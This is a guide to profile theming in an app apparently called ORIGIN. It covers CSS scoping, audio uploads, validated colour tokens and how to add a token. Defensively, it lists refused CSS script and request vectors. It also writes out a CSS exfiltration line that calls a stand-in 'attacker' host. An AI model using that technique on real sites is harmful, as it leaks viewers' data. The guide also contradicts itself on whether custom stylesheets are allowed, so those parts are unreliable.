# Profile styling guide

A profile can be themed by its owner without letting anyone run code on other
people's pages. This is how that works, what you can change, and how to extend
it.

Two things you can set, both from **Profile → Your stylesheet**:

| What | Where it goes | Limits |
|---|---|---|
| Stylesheet | rewritten and scoped to your card, stored with your account | 4000 chars, no `url()`, no `@import`, no `position:fixed`, no at-rules, no nesting |
| Profile track | `state/media/<sha256>.wav` on the server | mp3 / ogg / wav / m4a / webm, under 700 KB |

## Custom stylesheet

Write ordinary CSS and target the profile the way you would any page:

```css
:root { --p-accent: #ff7a9c; --p-accent2: #7dcfff; }
.profile-banner { height: 190px; }
.profile-stats b { color: #ffd7a8; }
```

The server rewrites every selector before saving, so the stored value looks
like this and cannot escape the card:

```css
#profileCard { --p-accent: #ff7a9c; --p-accent2: #7dcfff; }
#profileCard .profile-banner { height: 190px; }
#profileCard .profile-stats b { color: #ffd7a8; }
```

`:root`, `html` and `body` are rewritten to `#profileCard` rather than refused,
because that is how people naturally write a theme. Anything that is not a
plain `selector { declarations }` rule is refused with a message naming the
reason. Selectors starting with `#` are left alone so you can style a specific
id inside your card.

Refused, because each one is a real attack or a real nuisance:

* `url(…)` — an outbound request to a host you chose, carrying the viewer's IP.
* `@import` — pull in a stylesheet from anywhere, bypassing the checks above.
* `position: fixed` — pin a fake sign-in form over the whole app.
* `expression(…)`, `behavior:`, `-moz-binding` — old script vectors.
* `@media` and nested blocks — not supported by the simple scoper; refused
  instead of silently mangling your sheet.

## Profile track

Pick an audio file in **Profile → Your stylesheet → Profile track**. The browser
sends it as base64, the server checks the MIME type and size, writes the bytes
to `state/media/<sha256>.<ext>`, and stores only that filename on your account.
It is served back at `/api/media/<file>` with an immutable cache header.

Nothing autoplays. The player is a normal `<audio controls>` with
`preload="none"`, so a profile view costs one HTTP request only if the visitor
presses play. Only `<64 hex>.<ext>` is ever served, so a crafted path cannot
read another file.

## Replacing a track

Uploading another file writes a new content-addressed name and points your
account at it. The old file stays on disk (nobody else can reference it, since
names are only stored on accounts) — delete it from `state/media/` when you
clean up.

## Why there is no "paste your own CSS" box

A profile is HTML other people load. If a profile could inject arbitrary CSS it
could: cover the page with a fake sign-in form, hide the moderation buttons,
leak data with `background: url(https://attacker/?v=…)` on attribute-dependent
selectors, or freeze the tab. That is why every large site with profile
customisation (MySpace learned this the hard way) exposes a **token list**, not a
stylesheet.

So ORIGIN stores three validated colours and applies them as CSS custom
properties. You get real theming with none of the injection surface.

## What you can set

| Field | CSS variable | Used by |
|---|---|---|
| `accent` | `--p-accent` | banner's left glow, avatar gradient start |
| `accent2` | `--p-accent2` | banner's right glow, avatar gradient end |
| `banner` | `--p-banner` | banner base colour behind the glows |

All three are `#rrggbb`. Empty means "use the Tokyo Night default".

Set them from the profile page's colour swatches, or directly:

```bash
curl -X POST http://localhost:3003/api/account/theme \
  -H 'Content-Type: application/json' \
  --cookie 'origin_session=…' \
  -d '{"accent":"#7dcfff","accent2":"#bb9af7","banner":"#16161e"}'
```

The server rejects anything that is not `#rrggbb` with `400`. It never stores
CSS, HTML or a URL, so there is nothing to sanitise at render time.

## What the tokens look like in the stylesheet

```css
.profile{
  --p-accent:#7aa2f7;
  --p-accent2:#bb9af7;
  --p-banner:#1b1f2e;
}
.profile-banner{
  background:
    radial-gradient(620px 240px at 12% 0%,
      color-mix(in oklab, var(--p-accent) 60%, transparent), transparent 70%),
    radial-gradient(540px 250px at 78% 20%,
      color-mix(in oklab, var(--p-accent2) 55%, transparent), transparent 70%),
    linear-gradient(120deg, var(--p-banner), #24283b);
}
#profileAvatar{background:linear-gradient(145deg,var(--p-accent),var(--p-accent2))}
```

`color-mix` keeps one colour token useful at several opacities, so three stored
values produce a full banner instead of a flat rectangle.

## Adding a new token

Say you want a per-profile accent on the role badge too.

1. **Server** — add the field to `Theme` in `server/rust/src/social.rs`, and
   validate it in `set_theme`:

   ```rust
   if !is_hex(&req.badge) {
       return json_err(StatusCode::BAD_REQUEST, "colours must be #rrggbb");
   }
   ```

   Validation is the whole security boundary. Keep it a closed shape: a hex
   colour, an enum, a number with bounds. Never a free-form string that ends up
   in a `style` or `href` attribute.

2. **Client** — apply it in `applyTheme()` in `web/app.js`:

   ```js
   card.style.setProperty('--p-badge', safe(t && t.badge, '#565f89'));
   ```

   `safe()` checks `/^#[0-9a-f]{6}$/i` before writing. Keep that check even
   though the server validates: defence in depth costs one regex.

3. **Stylesheet** — use it with a fallback: `color: var(--p-badge, #565f89)`.

4. **Test** — `cargo test --release`, then POST a bad value (`"red"`,
   `"#12"`, `"url(x)"`) and confirm `400`.

## Things that must never become tokens

* `background-image: url(…)` — turns a profile view into an outbound request
  with the viewer's IP.
* Anything starting `javascript:` or `expression(`.
* Selectors, `@import`, or a raw `style` string passed through.
* Fonts by `@font-face` URL; if you want fonts, ship them with the app and let a
  profile pick from a fixed list by name.

## Layout you can rely on

The profile is a three-part stack:

```
.profile
├── .profile-banner          # colours only
├── .profile-body            # avatar, name, role badge, actions
│   ├── .profile-id  h1 / .sub / .meta
│   └── .profile-actions     # theme swatches + edit
└── .profile-stats           # styles · threads · moderates
```

Below it, `.two-col` holds published styles (masonry, same card component as the
feed) and the system panel. Cards come from `feedCard()` in `web/app.js`, so a
profile's styles and the feed look identical by construction rather than by
copy-pasting CSS.

## Feed cards

A style record is:

```json
{
  "name": "cyan terminal",
  "palette": ["#16161e", "#7dcfff", "#2ac3de", "#9ece6a"],
  "tags": ["cool", "crisp"],
  "author": "you",
  "uses": 0
}
```

`palette` needs 4–8 `#rrggbb` values. The card draws them as a colour mosaic;
tall/short variants are picked deterministically from the record id so the
masonry layout is stable across reloads instead of reshuffling.
